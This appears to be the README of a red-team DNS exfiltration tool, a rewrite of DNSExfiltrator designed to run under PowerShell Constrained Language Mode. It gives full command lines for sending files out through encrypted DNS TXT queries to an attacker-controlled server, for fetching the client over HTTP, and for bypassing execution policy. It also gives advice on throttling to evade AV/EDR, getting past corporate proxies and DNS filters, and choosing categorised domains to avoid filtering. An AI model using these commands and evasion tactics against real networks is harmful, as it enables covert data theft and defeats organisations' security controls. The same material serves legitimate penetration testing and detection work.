# DNSExfiltrator - CLM-Safe Rewrite

Python 3 + PowerShell rewrite of [Arno0x/DNSExfiltrator](https://github.com/Arno0x/DNSExfiltrator). Same parameters as the original. No external dependencies.

**What changed from the original:**

| | Original | This rewrite |
|---|---|---|
| Server | Python 2, requires `dnslib` | Python 3, stdlib only |
| Client | Embedded .NET assembly via `[Reflection.Assembly]::Load` | Pure PowerShell cmdlets + `nslookup.exe` |
| CLM | Blocked | Works in Constrained Language Mode |

The server accepts connections from both the original Arno0x client and this rewrite.

## Files

| File | Description |
|---|---|
| `dnsexfiltrator.py` | Server (Python 3, runs on Kali/Linux) |
| `Invoke-DNSExfiltrator.ps1` | Client (PowerShell, runs on Windows) |
| `requirements.txt` | No external dependencies |

---

## Prerequisites

**Server (Kali/Linux):**

- Python 3.6 or later (included with Kali)
- Root/sudo access (server binds UDP port 53)
- No `pip install` needed - uses only the Python standard library

**Client (Windows):**

- PowerShell 5.1 (included with Windows 10/11 and Server 2016+) or PowerShell 7+
- `nslookup.exe` (included with every Windows installation)
- No modules, no assemblies, no `pip`/`nuget`/`Install-Module`
- Works in Constrained Language Mode (AppLocker, WDAC, etc.)

**Network:**

- DNS (UDP port 53) must be reachable from the client to the server
- If you are testing locally or on an internal network, point the client
  directly at the server IP with `-s`
- For use over the internet, you need a domain with an NS record pointing
  to your server (see "DNS Setup for Internet Use" below)

---

## Installation

### Server (Kali/Linux)

```bash
# Copy the server script to your working directory
cp dnsexfiltrator.py /opt/dnsexfiltrator/
cd /opt/dnsexfiltrator/

# Verify it runs
python3 dnsexfiltrator.py --help
```

No `pip install` required. The `requirements.txt` is included for
completeness but lists no packages.

### Client (Windows)

1. Transfer `Invoke-DNSExfiltrator.ps1` to the Windows host (download,
   SMB copy, USB, or paste into a file).

2. If execution policy blocks scripts:

   ```powershell
   # Option A: bypass for this session only
   powershell -ExecutionPolicy Bypass

   # Option B: load directly without changing policy
   . .\Invoke-DNSExfiltrator.ps1
   ```

3. Import the module:

   ```powershell
   Import-Module .\Invoke-DNSExfiltrator.ps1
   ```

4. Verify it loaded:

   ```powershell
   Get-Command Invoke-DNSExfiltrator
   ```

No admin rights required on the client. No external modules to install.

---

## Usage

### Step 1: Start the server on Kali

```bash
sudo python3 dnsexfiltrator.py -d mydomain.com -p password
```

| Parameter | Required | Description |
|---|---|---|
| `-d` / `--domain` | Yes | Domain name to use for DNS requests |
| `-p` / `--password` | Yes | Password used to encrypt/decrypt the data |

The server will print:

```
[*] DNS server listening on port 53
[*] Domain: mydomain.com
[*] Password: password
[*] Waiting for queries...
```

Leave it running and move to the client.

### Step 2: Run the client on Windows

```powershell
Import-Module .\Invoke-DNSExfiltrator.ps1
Invoke-DNSExfiltrator -i <file> -d <domain> -p <password> [-s <server>] [-t <ms>] [-r <bytes>] [-l <chars>]
```

| Parameter | Alias | Required | Description | Default |
|---|---|---|---|---|
| `-i` | `-InputFile` | Yes | The file to exfiltrate | - |
| `-d` | `-DomainName` | Yes | Domain name for DNS requests (must match server) | - |
| `-p` | `-Password` | Yes | Password to encrypt the data (must match server) | - |
| `-s` | `-DNSServer` | No | DNS server IP to send queries to | System DNS |
| `-t` | `-ThrottleTime` | No | Milliseconds to wait between requests | `0` |
| `-r` | `-RequestMaxSize` | No | Max DNS request size in bytes | `255` |
| `-l` | `-LabelMaxSize` | No | Max label size in chars (max 63) | `63` |

### Step 3: Retrieve the file on Kali

The server writes `<filename>.zip` in its working directory. Unzip it:

```bash
unzip test.txt.zip
cat test.txt
```

---

## Examples

### Basic - direct to server IP (lab/internal network)

**Kali:**

```bash
sudo python3 dnsexfiltrator.py -d mydomain.com -p password
```

**Windows:**

```powershell
Import-Module .\Invoke-DNSExfiltrator.ps1
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
```

### With throttling (avoid detection / packet loss)

```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134 -t 500
```

This waits 500ms between each DNS query.

### Reduce label size (strict DNS resolvers)

```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134 -t 100 -l 40
```

Smaller labels mean more queries but better compatibility with
resolvers that truncate long labels.

### Over the internet (using a real domain)

```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d exfil.yourdomain.com -p password
```

When `-s` is omitted, queries go through the system's DNS resolver,
which forwards them to the authoritative server for `yourdomain.com`
(your Kali box, if DNS is configured correctly - see below).

---

## Full Walkthrough

This section walks through a complete demonstration from start to finish.

### 1. Prepare the server (Kali)

```bash
# Create a working directory
mkdir -p /opt/dnsexfiltrator && cd /opt/dnsexfiltrator

# Copy the server script
cp ~/dnstunnel/dnsexfiltrator.py .

# Start listening (requires root for port 53)
sudo python3 dnsexfiltrator.py -d mydomain.com -p password
```

Output:

```
[*] DNS server listening on port 53
[*] Domain: mydomain.com
[*] Password: password
[*] Waiting for queries...
```

### 2. Transfer the client to Windows

Copy `Invoke-DNSExfiltrator.ps1` to the Windows target using any method:

```bash
# From Kali - serve it over HTTP
cd ~/dnstunnel && python3 -m http.server 8080
```

```powershell
# On Windows - download it
Invoke-WebRequest -Uri http://192.168.46.134:8080/Invoke-DNSExfiltrator.ps1 -OutFile C:\analysis\Invoke-DNSExfiltrator.ps1
```

Or copy it via SMB, RDP clipboard, USB, etc.

### 3. Run the client (Windows)

```powershell
cd C:\analysis
Import-Module .\Invoke-DNSExfiltrator.ps1
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
```

Client output:

```
[*] DNSExfiltrator (CLM-safe rewrite)
[*] File: c:\analysis\test.txt
[*] Read 14 bytes
[*] Compressed to 130 bytes
[*] RC4 encrypted with password [password]
[*] Chunks: 5 | Label size: 63 | Server: 192.168.46.134
[*] Domain: mydomain.com

[>] INIT
[>]     1/5  (20%)
[>]     2/5  (40%)
[>]     3/5  (60%)
[>]     4/5  (80%)
[>]     5/5  (100%)

[+] Done - 130 bytes sent in 5 queries (1.2s)
```

### 4. Check the server (Kali)

The server shows progress and writes the file:

```
[+] Data is hex-encoded (CLM-safe client)
[+] INIT received: file=test.txt, chunks=5
    [########################################] 5/5 (100%)
[+] All 5 chunks received
[+] Decoding hex...
[+] Decrypting using password [password]...
[+] File saved: test.txt.zip (130 bytes)
```

### 5. Extract the file

```bash
unzip test.txt.zip
cat test.txt
```

---

## DNS Setup for Internet Use

For exfiltration over the internet (not direct `-s` to your IP), you need
DNS configured so queries for your domain reach your server:

1. Register or use a domain you own (e.g. `yourdomain.com`)
2. Create a subdomain for exfiltration (e.g. `exfil.yourdomain.com`)
3. Set an **NS record** for that subdomain pointing to your server:

   ```
   exfil.yourdomain.com.  NS  ns1.yourdomain.com.
   ns1.yourdomain.com.    A   <YOUR_SERVER_PUBLIC_IP>
   ```

4. Start the server:

   ```bash
   sudo python3 dnsexfiltrator.py -d exfil.yourdomain.com -p password
   ```

5. On the client, omit `-s` so queries go through the normal DNS chain:

   ```powershell
   Invoke-DNSExfiltrator -i c:\analysis\test.txt -d exfil.yourdomain.com -p password
   ```

The client's local DNS resolver will recursively resolve
`*.exfil.yourdomain.com` and forward the queries to your server.

For **lab/internal testing**, skip all of this and use `-s 192.168.46.134` to
send queries directly to your server.

---

## Server Reference

```
usage: dnsexfiltrator.py [-h] -d DOMAIN -p PASSWORD

DNSExfiltrator Server (Python 3)

optional arguments:
  -h, --help            show this help message and exit
  -d DOMAIN, --domain DOMAIN
                        Domain name to use for DNS requests
  -p PASSWORD, --password PASSWORD
                        Password used to decrypt the exfiltrated data
```

- Listens on UDP port 53 on all interfaces (requires root/sudo)
- Output: `<filename>.zip` in the current working directory
- Supports hex (CLM-safe client), Base32, and Base64URL (original client) encoding
- RC4-decrypts with the provided password
- Displays a progress bar as chunks arrive
- 30-second timeout: if chunks stop arriving, assembles and saves what it has
- Press Ctrl+C to stop

---

## How It Works

```
Client                                          Server
  |                                               |
  |  1. Read file                                 |
  |  2. Compress to zip (Compress-Archive)        |
  |  3. RC4 encrypt with password                 |
  |  4. Hex-encode encrypted bytes                |
  |  5. Split into DNS-label-sized chunks         |
  |                                               |
  |-- INIT.<hex("filename|chunks")>.<domain> ---->|  "OK"
  |-- 0.<hex_chunk_0>.<domain> ------------------>|  "0"
  |-- 1.<hex_chunk_1>.<domain> ------------------>|  "1"
  |-- ...                                         |  ...
  |-- N.<hex_chunk_N>.<domain> ------------------>|  "N"
  |                                               |
  |                          6. Reassemble chunks |
  |                          7. Decode hex         |
  |                          8. RC4 decrypt        |
  |                          9. Write .zip file    |
```

All queries are DNS TXT records. The server responds with a TXT answer
(the chunk number or "OK") so `nslookup.exe` does not hang or retry.

---

## Constrained Language Mode

The original client embeds a full .NET assembly and loads it with
`[Reflection.Assembly]::Load`, which is the first thing CLM blocks.
This rewrite replaces every .NET dependency:

| Feature | Original | CLM-safe replacement |
|---|---|---|
| Core engine | `[Reflection.Assembly]::Load` (embedded DLL) | Pure PowerShell |
| File read | `[IO.File]::ReadAllBytes` | `Get-Content -Encoding Byte` |
| Compression | `[IO.Compression.ZipArchive]` | `Compress-Archive` cmdlet |
| Encryption | RC4 via .NET classes | RC4 via `-bxor` operator loop |
| Encoding | Base32/Base64 via `[Convert]` | Hex via `'{0:x2}' -f` |
| DNS queries | P/Invoke `dnsapi.dll DnsQuery_W` | `nslookup.exe` |

---

## Differences from Original

**Removed** (not available without .NET):

- `-b32` (Base32 encoding) - this rewrite uses hex encoding, which is
  case-insensitive by nature, so the problem Base32 solved (DNS resolvers
  mangling case) does not apply
- `-h` (DNS-over-HTTPS via Google/CloudFlare) - requires HTTP client
  classes blocked by CLM
- C# executable (`dnsExfiltrator.exe`) and JScript (`dnsExfiltrator.js`)
  wrappers

**Changed:**

- Encoding is hex instead of Base64URL/Base32 (slightly larger on the wire
  but case-safe and simpler)
- Server output is still `<filename>.zip` (same as original)

**Kept identical:**

- Server parameters: `-d <domain> -p <password>`
- Client parameters: `-i`, `-d`, `-p`, `-s`, `-t`, `-r`, `-l`
- Protocol flow: INIT -> numbered chunks -> reassemble -> decrypt -> write zip
- RC4 encryption with the same password on both sides
- Server is backward-compatible with the original Arno0x client (Base32/Base64URL)

---

## Troubleshooting

**Server: `OSError: [Errno 98] Address already in use`**

Another process is using port 53 (usually `systemd-resolved`).

```bash
# Check what's on port 53
sudo ss -ulnp | grep :53

# Stop systemd-resolved temporarily
sudo systemctl stop systemd-resolved

# Or kill a previous server instance
sudo kill $(pgrep -f dnsexfiltrator)
```

**Client: script blocked by execution policy**

```powershell
# Option 1: bypass for this session
powershell -ExecutionPolicy Bypass -File .\Invoke-DNSExfiltrator.ps1

# Option 2: dot-source it
. .\Invoke-DNSExfiltrator.ps1
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
```

**Client: no response / queries timing out**

- Verify the server is running and listening: `sudo ss -ulnp | grep :53`
- Verify network connectivity: `nslookup -type=TXT test.mydomain.com 192.168.46.134`
- Check firewall rules allow UDP 53 inbound on the server
- Try adding `-t 200` to slow down queries (packet loss under load)

**Client: parser error / string terminator error**

- Ensure the file has no non-ASCII characters (curly quotes, em-dashes)
- Re-download the file or copy from a known-good source

**Server: no output file after transfer**

- Check the server's working directory (`pwd`)
- Look for the `.zip` file: `ls -la *.zip`
- Verify the password matches between client and server

**Server: transfer stalls / incomplete**

- The server has a 30-second timeout. If no new chunks arrive for 30
  seconds, it saves what it received and reports missing chunks.
- For large files, add throttle on the client (`-t 50` or higher) to
  reduce UDP packet loss.
- AV/EDR may block rapid DNS queries. Try `-t 500` for stealth.

**Client: re-importing after update**

If you updated the script, force PowerShell to reload it:

```powershell
Import-Module .\Invoke-DNSExfiltrator.ps1 -Force
```

---

## Corporate Environment / Proxy Bypass

DNS tunneling bypasses HTTP/HTTPS proxies by design. Web traffic goes
through the proxy, but DNS queries travel a separate path (UDP port 53)
to the DNS resolver. `nslookup.exe` talks directly to the DNS server,
not through any HTTP proxy.

**How it works in a corporate network:**

1. The client sends `*.mydomain.com` TXT queries to the corporate DNS resolver
2. The corporate resolver cannot resolve `mydomain.com` locally, so it
   forwards the query upstream (recursive resolution)
3. The query reaches your authoritative DNS server (your Kali box, via
   the NS record you configured)
4. The response travels back the same path

**For corporate testing**, omit `-s` so queries go through the normal
DNS resolution chain:

```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d exfil.yourdomain.com -p password -t 500
```

**What could block DNS tunneling:**

| Control | Impact | Mitigation |
|---|---|---|
| DNS filtering (Zscaler, Cisco Umbrella, Infoblox) | May block TXT queries to unknown/uncategorized domains | Use a domain with an established category, or test against the specific filter |
| DNS allowlisting | Only approved domains resolve (rare) | Cannot bypass without an approved domain |
| DNS inspection / DPI | Deep packet inspection flags anomalous DNS payloads | Use `-t 500` or higher to reduce query rate; smaller `-l` values reduce label size |
| EDR / AV rate detection | Flags high-volume DNS queries from a single process | Use `-t 500`+ to stay under thresholds |
| Split-horizon DNS | Internal resolver only resolves internal domains | External queries may still forward upstream; test to confirm |
| DNS over internal resolver only (firewall blocks outbound UDP 53) | Client cannot reach external DNS directly | Use system DNS (omit `-s`); queries will go through the internal resolver which forwards upstream |

**Key point:** Even in environments with an HTTP proxy, DNS almost always
works because every machine needs DNS to function. The proxy itself uses
DNS to resolve the hostnames clients request.

---

## Test Plan

Use these tests to verify full functionality of both client and server.
Run each test from a clean state (restart the server between tests).

All tests use:
- **Server (Kali):** `sudo python3 dnsexfiltrator.py -d mydomain.com -p password`
- **Domain:** `mydomain.com`
- **Password:** `password`
- **Server IP:** `192.168.46.134`

### Test 1: Basic transfer - small text file

Verifies the core pipeline: compress, encrypt, chunk, transmit, reassemble, decrypt.

**Windows:**
```powershell
Import-Module .\Invoke-DNSExfiltrator.ps1 -Force
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
```

**Expected server output:**
```
[+] Data is hex-encoded (CLM-safe client)
[+] INIT received: file=test.txt, chunks=5
    [########################################] 5/5 (100%)
[+] All 5 chunks received
[+] Decoding hex...
[+] Decrypting using password [password]...
[+] File saved: test.txt.zip (130 bytes)
```

**Verify on Kali:**
```bash
unzip -o test.txt.zip
cat test.txt
# Content should match the original file
```

**Pass criteria:** File content matches the original. No errors on client or server.

---

### Test 2: Throttled transfer

Verifies the `-t` throttle parameter works and does not break the transfer.

**Windows:**
```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134 -t 500
```

**Pass criteria:** Transfer completes. Client output shows ~500ms between
each chunk. Server receives all chunks and writes the file. Content matches.

---

### Test 3: Reduced label size

Verifies the `-l` parameter splits data into smaller chunks correctly.

**Windows:**
```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134 -l 20
```

**Pass criteria:** Client reports more chunks than the default (smaller
labels = more chunks). Server receives all chunks, reassembles, and
the file content matches.

---

### Test 4: Binary file transfer

Verifies non-text files survive the compress/encrypt/encode pipeline.

**Windows (create a test binary file first):**
```powershell
# Create a small binary test file
[byte[]]$bytes = 0..255
$bytes | Set-Content c:\analysis\binary_test.bin -Encoding Byte
Invoke-DNSExfiltrator -i c:\analysis\binary_test.bin -d mydomain.com -p password -s 192.168.46.134
```

**Verify on Kali:**
```bash
unzip -o binary_test.bin.zip
xxd binary_test.bin | head
# Should show bytes 00 through FF in order
```

**Pass criteria:** Binary content is identical after transfer. No corruption.

---

### Test 5: Large file with throttle

Verifies transfer of a larger file. Use throttle to avoid packet loss.

**Windows:**
```powershell
# Create a ~10KB test file
"A" * 10000 | Set-Content c:\analysis\large_test.txt
Invoke-DNSExfiltrator -i c:\analysis\large_test.txt -d mydomain.com -p password -s 192.168.46.134 -t 50
```

**Pass criteria:** Server progress bar advances to 100%. File saved
message appears. Extracted content matches. Note the chunk count and
total transfer time.

---

### Test 6: Wrong password

Verifies the server handles password mismatch gracefully.

**Windows:**
```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p wrongpass -s 192.168.46.134
```

**Pass criteria:** Server receives and saves the file (RC4 decryption
does not error on wrong keys - it produces garbage). The `.zip` file will
be corrupt / unreadable. `unzip` will report an error. This confirms
encryption is working - without the correct password the data is useless.

---

### Test 7: Server timeout on incomplete transfer

Verifies the server recovers if the client is interrupted mid-transfer.

**Windows:**
```powershell
# Start a large throttled transfer and cancel mid-way with Ctrl+C
"B" * 10000 | Set-Content c:\analysis\timeout_test.txt
Invoke-DNSExfiltrator -i c:\analysis\timeout_test.txt -d mydomain.com -p password -s 192.168.46.134 -t 200
# Press Ctrl+C after a few chunks are sent
```

**Expected server output (after 30 seconds of no new chunks):**
```
[!] Timeout: 15/320 chunks received, 305 missing
[!] Assembling with what we have...
[+] File saved: timeout_test.txt.zip (xxx bytes) [PARTIAL - may be corrupt]
```

**Pass criteria:** Server does not hang. It reports the timeout, lists
missing chunks, and resets to accept new transfers.

---

### Test 8: Multiple sequential transfers

Verifies the server resets state correctly between transfers.

**Windows:**
```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
# Wait for completion, then send a second file
"Second file content" | Set-Content c:\analysis\test2.txt
Invoke-DNSExfiltrator -i c:\analysis\test2.txt -d mydomain.com -p password -s 192.168.46.134
```

**Pass criteria:** Both files are saved on the server. `test.txt.zip` and
`test2.txt.zip` both exist and contain the correct content.

---

### Test 9: DNS traffic verification with tcpdump

Verifies the DNS queries are actually TXT records on the wire.

**Kali (separate terminal):**
```bash
sudo tcpdump -i any udp port 53 -n -c 20
```

**Windows:**
```powershell
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
```

**Pass criteria:** tcpdump shows:
- TXT queries with `init.` prefix (the INIT handshake)
- TXT queries with numeric prefixes (`0.`, `1.`, `2.`, ...) containing hex data
- All queries end with `.mydomain.com`
- Server responds with TXT answers

---

### Test 10: Constrained Language Mode

Verifies the client works under CLM restrictions.

**Windows (requires admin to enable CLM):**
```powershell
# Enable CLM for this session
$ExecutionContext.SessionState.LanguageMode = "ConstrainedLanguage"

# Verify CLM is active
$ExecutionContext.SessionState.LanguageMode
# Should output: ConstrainedLanguage

# Run the transfer
Import-Module .\Invoke-DNSExfiltrator.ps1 -Force
Invoke-DNSExfiltrator -i c:\analysis\test.txt -d mydomain.com -p password -s 192.168.46.134
```

**Pass criteria:** Transfer completes without errors. No "not allowed in
Constrained Language Mode" messages. File content matches on the server.

---

### Test Results Summary

| # | Test | Status | Notes |
|---|---|---|---|
| 1 | Basic transfer | | |
| 2 | Throttled transfer | | |
| 3 | Reduced label size | | |
| 4 | Binary file | | |
| 5 | Large file | | |
| 6 | Wrong password | | |
| 7 | Server timeout | | |
| 8 | Multiple transfers | | |
| 9 | DNS traffic verification | | |
| 10 | Constrained Language Mode | | |
